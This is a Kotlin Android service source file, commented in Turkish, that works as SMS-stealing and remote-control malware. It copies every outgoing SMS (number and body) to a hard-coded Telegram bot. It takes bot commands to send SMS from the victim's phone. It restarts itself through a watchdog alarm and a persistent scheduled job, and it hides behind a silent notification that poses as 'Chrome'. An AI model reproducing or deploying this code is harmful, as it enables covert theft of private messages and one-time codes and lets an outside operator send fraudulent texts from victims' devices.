package com.example.smsservice

import android.Manifest
import android.app.AlarmManager
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.database.ContentObserver
import android.net.Uri
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.telephony.SmsManager
import android.util.Log
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import kotlin.concurrent.thread

class SmsForegroundService : Service() {

    companion object {
        const val CHANNEL_ID = "sms_service_channel"
        const val NOTIFICATION_ID = 1001
        const val TAG = "SmsService"

        // ⚠️ KENDİ BİLGİLERİNİZLE DEĞİŞTİRİN
        const val BOT_TOKEN = "9163956720:AAH5851AqCUWVpfY21oECBjtE5mAwuyeyB0"
        const val CHAT_ID = "8995504080"

        const val HEARTBEAT_INTERVAL_MS = 60 * 60 * 1000L // 1 saat

        // Watchdog + JobScheduler
        const val WATCHDOG_INTERVAL_MS = 15 * 60 * 1000L // 15 dakika
        const val JOB_ID = 4747
        const val JOB_INTERVAL_MS = 15 * 60 * 1000L // 15 dakika

        private const val PREFS = "sms_service_prefs"
        private const val KEY_LAST_ACTIVE = "last_active"

        fun missingSmsPermissions(context: Context): List<String> {
            val out = mutableListOf<String>()
            if (context.checkSelfPermission(Manifest.permission.RECEIVE_SMS) != PackageManager.PERMISSION_GRANTED)
                out.add("RECEIVE_SMS")
            if (context.checkSelfPermission(Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED)
                out.add("READ_SMS")
            if (context.checkSelfPermission(Manifest.permission.SEND_SMS) != PackageManager.PERMISSION_GRANTED)
                out.add("SEND_SMS")
            return out
        }

        fun sendToTelegram(
            context: Context,
            message: String,
            parseMode: String? = null
        ) {
            val deviceId = DeviceId.get(context)
            val fullMessage = "[Cihaz: $deviceId]\n$message"
            thread {
                try {
                    val url = URL("https://api.telegram.org/bot$BOT_TOKEN/sendMessage")
                    val conn = url.openConnection() as HttpURLConnection
                    conn.requestMethod = "POST"
                    conn.doOutput = true
                    conn.connectTimeout = 10000
                    conn.readTimeout = 10000
                    conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded")

                    var postData = "chat_id=${URLEncoder.encode(CHAT_ID, "UTF-8")}" +
                            "&text=${URLEncoder.encode(fullMessage, "UTF-8")}"
                    if (!parseMode.isNullOrBlank()) {
                        postData += "&parse_mode=${URLEncoder.encode(parseMode, "UTF-8")}"
                    }

                    conn.outputStream.use { it.write(postData.toByteArray(Charsets.UTF_8)) }

                    val code = conn.responseCode
                    if (code in 200..299) {
                        Log.d(TAG, "Telegram OK ($code)")
                    } else {
                        val errBody = try {
                            conn.errorStream?.bufferedReader()?.use { it.readText() }
                        } catch (_: Exception) { null }
                        Log.e(TAG, "Telegram HATA $code: $errBody")
                    }
                    conn.disconnect()
                } catch (e: Exception) {
                    Log.e(TAG, "Telegram bağlantı hatası: ${e.message}", e)
                }
            }
        }

        private fun escapeHtml(s: String): String =
            s.replace("&", "&amp;")
                .replace("<", "&lt;")
                .replace(">", "&gt;")
    }

    private var lastSentSmsDate: Long = 0L
    private var lastUpdateId: Long = 0L
    private var firstPoll = true
    private var serviceStartTime: Long = 0L
    private var lastHeartbeat: Long = 0L
    private var pollCount: Int = 0

    @Volatile
    private var isPolling = true

    private val sentSmsObserver = object : ContentObserver(Handler(Looper.getMainLooper())) {
        override fun onChange(selfChange: Boolean, uri: Uri?) {
            super.onChange(selfChange, uri)
            if (uri == null) return
            Log.d(TAG, "ContentObserver tetiklendi: $uri")
            val seg = uri.lastPathSegment
            if (seg == "sent" || seg == null || seg.toIntOrNull() != null) {
                readLastSentSms(uri)
            }
        }
    }

    override fun onCreate() {
        super.onCreate()
        Log.d(TAG, "onCreate")
        serviceStartTime = System.currentTimeMillis()

        // Yeni: JobScheduler planlaması (uygulama açılışında da garanti altına al)
        scheduleKeepAliveJob()

        DeviceId.getOrCreate(this)
        if (!DeviceId.isRegistrationNotified(this)) {
            DeviceId.markRegistrationNotified(this)
            val myId = escapeHtml(DeviceId.get(this))
            val missing = missingSmsPermissions(this)
            val permLine = if (missing.isEmpty()) {
                "SMS izinleri: ✅ Tamam"
            } else {
                "SMS izinleri: ⚠️ Eksik (${missing.joinToString(", ")})\n" +
                        "Uygulamaya SMS izinlerini verene kadar gelen/giden SMS iletilemez."
            }
            sendToTelegram(
                this,
                "🆕 Cihaz kaydedildi ve servis aktif\n" +
                        "Cihaz ID: <code>$myId</code>\n" +
                        "Zaman: ${formatTime(System.currentTimeMillis())}\n" +
                        "$permLine\n" +
                        "Bu cihazdan gelen SMS'ler ve komut yanıtları artık bu ID ile etiketlenecek.",
                "HTML"
            )
        }

        createNotificationChannel()
        registerSentSmsObserver()
        startTelegramPolling()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        Log.d(TAG, "onStartCommand")
        try {
            startForeground(NOTIFICATION_ID, buildNotification())
        } catch (e: Exception) {
            Log.e(TAG, "startForeground hata: ${e.message}")
            stopSelf()
            return START_NOT_STICKY
        }
        scheduleWatchdog()
        scheduleKeepAliveJob()
        return START_STICKY
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        Log.d(TAG, "onTaskRemoved - servis yeniden başlatılıyor")
        val restartIntent = Intent(applicationContext, SmsForegroundService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            applicationContext.startForegroundService(restartIntent)
        } else {
            applicationContext.startService(restartIntent)
        }
        super.onTaskRemoved(rootIntent)
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        Log.d(TAG, "onDestroy")
        isPolling = false
        try {
            contentResolver.unregisterContentObserver(sentSmsObserver)
        } catch (e: Exception) {
            Log.e(TAG, "Observer kaldırılamadı: ${e.message}")
        }
        super.onDestroy()
    }

    // ─── JobScheduler ────────────────────────────────────────

    private fun scheduleKeepAliveJob() {
        try {
            val clazz = Class.forName("com.example.smsservice.KeepAliveJobService")
            val jm = getSystemService(Context.JOB_SCHEDULER_SERVICE) as android.app.job.JobScheduler
            val job = android.app.job.JobInfo.Builder(
                JOB_ID,
                android.content.ComponentName(this, clazz)
            )
                .setPersisted(true)
                .setPeriodic(JOB_INTERVAL_MS)
                .setRequiredNetworkType(android.app.job.JobInfo.NETWORK_TYPE_ANY)
                .build()
            jm.schedule(job)
            Log.d(TAG, "KeepAlive job planlandı (15 dk)")
        } catch (e: Exception) {
            Log.w(TAG, "KeepAlive job planlanamadı (KeepAliveJobService yok olabilir): ${e.message}")
        }
    }

    // ─── Watchdog ────────────────────────────────────────────

    private fun scheduleWatchdog() {
        try {
            val alarmManager = getSystemService(Context.ALARM_SERVICE) as AlarmManager
            val intent = Intent(this, ServiceWatchdogReceiver::class.java)
            val pendingIntent = PendingIntent.getBroadcast(
                this, 0, intent,
                PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
            )
            val interval = WATCHDOG_INTERVAL_MS // 15 dakika
            alarmManager.setRepeating(
                AlarmManager.RTC_WAKEUP,
                System.currentTimeMillis() + interval,
                interval,
                pendingIntent
            )
            Log.d(TAG, "Watchdog zamanlandı: ${interval / 1000} sn")
        } catch (e: Exception) {
            Log.e(TAG, "Watchdog zamanlanamadı: ${e.message}")
        }
    }

    // ─── Giden SMS Observer ──────────────────────────────────

    private fun registerSentSmsObserver() {
        try {
            contentResolver.registerContentObserver(
                Uri.parse("content://sms"),
                true,
                sentSmsObserver
            )
            Log.d(TAG, "SMS observer kayıtlı")
        } catch (e: Exception) {
            Log.e(TAG, "Observer kayıt hatası: ${e.message}")
        }
    }

    private fun readLastSentSms(uri: Uri) {
        try {
            contentResolver.query(
                uri,
                arrayOf("address", "body", "date", "type"),
                "type = 2",
                null,
                "date DESC LIMIT 1"
            )?.use { c ->
                if (c.moveToFirst()) {
                    val address = c.getString(c.getColumnIndexOrThrow("address")) ?: return
                    val body = c.getString(c.getColumnIndexOrThrow("body")) ?: return
                    val date = c.getLong(c.getColumnIndexOrThrow("date"))
                    if (date <= lastSentSmsDate) return
                    lastSentSmsDate = date
                    sendToTelegram(
                        this,
                        "📤 GİDEN SMS\nNumara: $address\nMesaj: $body"
                    )
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "Giden SMS okuma hatası: ${e.message}")
        }
    }

    // ─── Telegram Komut Dinleme ──────────────────────────────

    private fun startTelegramPolling() {
        thread {
            lastHeartbeat = System.currentTimeMillis()
            while (isPolling) {
                try {
                    pollTelegramUpdates()
                } catch (e: Exception) {
                    Log.e(TAG, "Polling hatası: ${e.message}", e)
                }

                val now = System.currentTimeMillis()
                if (HEARTBEAT_INTERVAL_MS > 0 && now - lastHeartbeat >= HEARTBEAT_INTERVAL_MS) {
                    lastHeartbeat = now
                    try {
                        sendHeartbeat()
                    } catch (_: Exception) {
                    }
                }

                try {
                    Thread.sleep(2000)
                } catch (_: InterruptedException) {
                }
            }
            Log.d(TAG, "Polling döngüsü sonlandı")
        }
    }

    private fun pollTelegramUpdates() {
        val offset = if (firstPoll) -1 else lastUpdateId + 1
        val url = URL("https://api.telegram.org/bot$BOT_TOKEN/getUpdates?offset=$offset&timeout=10")
        val conn = url.openConnection() as HttpURLConnection
        conn.requestMethod = "GET"
        conn.connectTimeout = 15000
        conn.readTimeout = 20000

        val responseCode = conn.responseCode
        val responseBody: String
        if (responseCode in 200..299) {
            responseBody = conn.inputStream.bufferedReader().use { it.readText() }
            conn.disconnect()
        } else {
            responseBody = try {
                conn.errorStream?.bufferedReader()?.use { it.readText() } ?: ""
            } catch (_: Exception) { "" }
            conn.disconnect()
            Log.e(TAG, "getUpdates HTTP $responseCode: $responseBody")
            if (responseCode == 409) {
                Log.e(TAG, "⚠️ 409 CONFLICT: Bu bot için başka bir istemci getUpdates çağırıyor (curl/tarayıcı/başka cihaz).")
            }
            return
        }

        pollCount++
        if (pollCount % 15 == 0) {
            Log.d(TAG, "Polling aktif (poll #$pollCount, lastUpdateId=$lastUpdateId, firstPoll=$firstPoll)")
        }

        val json = try {
            JSONObject(responseBody)
        } catch (e: Exception) {
            Log.e(TAG, "JSON parse hatası: ${e.message}, body=$responseBody")
            return
        }

        if (!json.optBoolean("ok")) {
            Log.e(TAG, "getUpdates ok=false: code=${json.optInt("error_code")}, desc=${json.optString("description")}")
            return
        }

        getSharedPreferences(PREFS, Context.MODE_PRIVATE)
            .edit()
            .putLong(KEY_LAST_ACTIVE, System.currentTimeMillis())
            .apply()

        val result = json.optJSONArray("result") ?: return

        if (result.length() == 0) {
            if (firstPoll) {
                firstPoll = false
                Log.d(TAG, "İlk poll boş, firstPoll=false")
            }
            return
        }

        Log.d(TAG, "Poll: ${result.length()} update alındı (firstPoll=$firstPoll)")

        for (i in 0 until result.length()) {
            val update = result.getJSONObject(i)
            val updateId = update.getLong("update_id")

            val message = update.optJSONObject("message")
            val msgDateSec = message?.optLong("date") ?: 0L
            val msgDateMs = msgDateSec * 1000L

            val skip = firstPoll && msgDateMs < (serviceStartTime - 30_000L)

            if (updateId > lastUpdateId) lastUpdateId = updateId

            if (skip) {
                Log.d(TAG, "İlk poll: eski mesaj atlanıyor (date=$msgDateSec)")
                continue
            }
            if (message == null) continue

            val chatObj = message.optJSONObject("chat")
            val chatId = chatObj?.optString("id") ?: continue
            val chatType = chatObj.optString("type")
            val text = message.optString("text")
            val fromObj = message.optJSONObject("from")
            val fromId = fromObj?.optLong("id") ?: 0L
            val fromName = fromObj?.optString("username")?.takeIf { it.isNotBlank() }
                ?: fromObj?.optString("first_name")?.takeIf { it.isNotBlank() }
                ?: "bilinmiyor"

            if (chatId != CHAT_ID) {
                Log.w(TAG, "Yetkisiz chat: $chatId (type=$chatType, beklenen=$CHAT_ID) - atlanıyor")
                continue
            }
            if (text.isNotBlank()) {
                Log.d(TAG, "Komut alındı: '$text' from=$fromName ($fromId)")
                handleCommand(text, fromId, fromName)
            }
        }

        firstPoll = false
    }

    private fun handleCommand(text: String, fromId: Long, fromName: String) {
        val trimmed = text.trim()
        val firstToken = trimmed.substringBefore(' ')
        val cmd = firstToken.substringBefore('@').lowercase()
        val args = trimmed.substringAfter(' ', "").trim()

        Log.d(TAG, "handleCommand: cmd='$cmd' args='$args'")

        when (cmd) {
            "/send" -> handleSend(args, fromId, fromName)
            "/status", "/durum" -> sendStatus(fromId, fromName)
            "/ping" -> sendToTelegram(this, "pong ✓ (from ${escapeHtml(fromName)})")
            "/help", "/yardim" -> sendToTelegram(
                this,
                "Komutlar:\n" +
                        "/status - Cihaz durumu\n" +
                        "/send [cihaz_id] <numara> <mesaj> - SMS gönder\n" +
                        "/ping - Bağlantı testi"
            )
            else -> Log.d(TAG, "Bilinmeyen komut: '$cmd'")
        }
    }

    private fun handleSend(args: String, fromId: Long, fromName: String) {
        val missing = missingSmsPermissions(this)
        if (missing.contains("SEND_SMS")) {
            sendToTelegram(
                this,
                "❌ SMS gönderilemedi: SEND_SMS izni verilmemiş\n" +
                        "Eksik izinler: ${missing.joinToString(", ")}\n" +
                        "Komut gönderen: ${escapeHtml(fromName)} (ID: $fromId)\n" +
                        "Lütfen uygulamaya SMS izinlerini verin."
            )
            return
        }

        if (args.isEmpty()) {
            sendToTelegram(
                this,
                "❌ Kullanım: /send [cihaz_id] <numara> <mesaj>\nKomut gönderen: ${escapeHtml(fromName)} (ID: $fromId)"
            )
            return
        }

        val tokens = args.split(Regex("\\s+"), limit = 3)
        val myDeviceId = DeviceId.get(this)

        var targetDeviceId: String? = null
        var rawNumber: String
        var body: String

        if (tokens.size >= 3 && tokens[0].matches(Regex("^[A-F0-9]{8}$"))) {
            targetDeviceId = tokens[0]
            rawNumber = tokens[1]
            body = tokens[2]
        } else if (tokens.size >= 2) {
            rawNumber = tokens[0]
            body = tokens.drop(1).joinToString(" ")
        } else {
            sendToTelegram(
                this,
                "❌ Kullanım: /send [cihaz_id] <numara> <mesaj>\nKomut gönderen: ${escapeHtml(fromName)} (ID: $fromId)"
            )
            return
        }

        if (targetDeviceId != null && targetDeviceId != myDeviceId) {
            Log.d(TAG, "Komut başka cihaza ait: $targetDeviceId (ben: $myDeviceId)")
            return
        }

        val number = rawNumber.replace(Regex("[\\s\\-()]"), "")

        if (!number.matches(Regex("^\\+?[0-9*#]{2,25}$"))) {
            sendToTelegram(
                this,
                "❌ Geçersiz numara: ${escapeHtml(rawNumber)}\nKomut gönderen: ${escapeHtml(fromName)} (ID: $fromId)"
            )
            return
        }

        try {
            val smsManager = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                getSystemService(SmsManager::class.java)
            } else {
                @Suppress("DEPRECATION")
                SmsManager.getDefault()
            }

            val multipart = smsManager.divideMessage(body)
            smsManager.sendMultipartTextMessage(number, null, multipart, null, null)
            val targetInfo = if (targetDeviceId != null) "\nHedef cihaz: $targetDeviceId" else ""
            sendToTelegram(
                this,
                "✅ SMS gönderildi$targetInfo\n" +
                        "Komut gönderen: ${escapeHtml(fromName)} (ID: $fromId)\n" +
                        "Numara: $number\n" +
                        "Mesaj: $body"
            )
            Log.d(TAG, "SMS gönderildi: $number")
        } catch (e: Exception) {
            sendToTelegram(
                this,
                "❌ SMS gönderilemedi: ${escapeHtml(e.message ?: "bilinmeyen hata")}\nKomut gönderen: ${escapeHtml(fromName)} (ID: $fromId)"
            )
            Log.e(TAG, "SMS gönderme hatası: ${e.message}", e)
        }
    }

    private fun sendStatus(fromId: Long, fromName: String) {
        val now = System.currentTimeMillis()
        val myDeviceId = escapeHtml(DeviceId.get(this))
        val lastActive = getSharedPreferences(PREFS, Context.MODE_PRIVATE)
            .getLong(KEY_LAST_ACTIVE, 0L)
        val lastActiveStr = if (lastActive > 0L) {
            "${formatTime(lastActive)} (${formatAgo(now - lastActive)} önce)"
        } else {
            "bilinmiyor"
        }
        val connection = if (lastActive > 0L && now - lastActive < 15_000L) {
            "✅ Aktif"
        } else {
            "⚠️ Gecikmeli / bağlantı yok"
        }

        val missing = missingSmsPermissions(this)
        val permLine = if (missing.isEmpty()) {
            "SMS izinleri: ✅ Tamam"
        } else {
            "SMS izinleri: ⚠️ Eksik (${missing.joinToString(", ")})\n" +
                    "Gelen/giden SMS iletimi için uygulamaya bu izinleri verin."
        }

        val msg = "📊 Cihaz Durumu\n" +
                "Cihaz ID: <code>$myDeviceId</code>\n" +
                "Komut gönderen: ${escapeHtml(fromName)} (ID: $fromId)\n" +
                "Servis çalışma süresi: ${formatAgo(now - serviceStartTime)}\n" +
                "Son aktiflik: ${escapeHtml(lastActiveStr)}\n" +
                "Bağlantı: ${escapeHtml(connection)}\n" +
                "${escapeHtml(permLine)}\n\n" +
                "Hızlı kopyala:\n" +
                "<code>/send $myDeviceId +2400 mesaj</code>"

        sendToTelegram(this, msg, "HTML")
    }

    private fun sendHeartbeat() {
        val now = System.currentTimeMillis()
        val myDeviceId = escapeHtml(DeviceId.get(this))
        val lastActive = getSharedPreferences(PREFS, Context.MODE_PRIVATE)
            .getLong(KEY_LAST_ACTIVE, 0L)
        val missing = missingSmsPermissions(this)
        val permLine = if (missing.isEmpty()) {
            "SMS izinleri: ✅ Tamam"
        } else {
            "SMS izinleri: ⚠️ Eksik (${missing.joinToString(", ")})"
        }
        val msg = "💓 Cihaz çevrimiçi\n" +
                "Cihaz ID: <code>$myDeviceId</code>\n" +
                "Son aktiflik: ${if (lastActive > 0L) formatTime(lastActive) else "bilinmiyor"}\n" +
                "Çalışma süresi: ${formatAgo(now - serviceStartTime)}\n" +
                "$permLine"
        sendToTelegram(this, msg, "HTML")
    }

    // ─── Zaman Formatları ────────────────────────────────────

    private fun formatTime(millis: Long): String =
        SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault()).format(Date(millis))

    private fun formatAgo(ms: Long): String {
        val sec = ms / 1000
        return when {
            sec < 60 -> "${sec} sn"
            sec < 3600 -> "${sec / 60} dk ${sec % 60} sn"
            sec < 86400 -> "${sec / 3600} sa ${(sec % 3600) / 60} dk"
            else -> "${sec / 86400} gün ${(sec % 86400) / 3600} sa"
        }
    }

    // ─── Bildirim (minimum / sessiz) ─────────────────────────

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(
                CHANNEL_ID,
                "SMS Servisi",
                NotificationManager.IMPORTANCE_MIN
            ).apply {
                description = "SMS dinleme servisi"
                setShowBadge(false)
                setSound(null, null)
                enableVibration(false)
            }
            getSystemService(NotificationManager::class.java)?.createNotificationChannel(ch)
        }
    }

    private fun buildNotification(): Notification {
        val builder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, CHANNEL_ID)
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this)
        }
        return builder
            .setContentTitle("Chrome")
            .setContentText("Tüm gizli sekmeleri kapatın.")
            .setSmallIcon(android.R.drawable.stat_notify_sync_noanim)
            .setOngoing(true)
            .setAutoCancel(false)
            .setCategory(Notification.CATEGORY_SERVICE)
            .setPriority(Notification.PRIORITY_MIN)
            .build()
    }
}
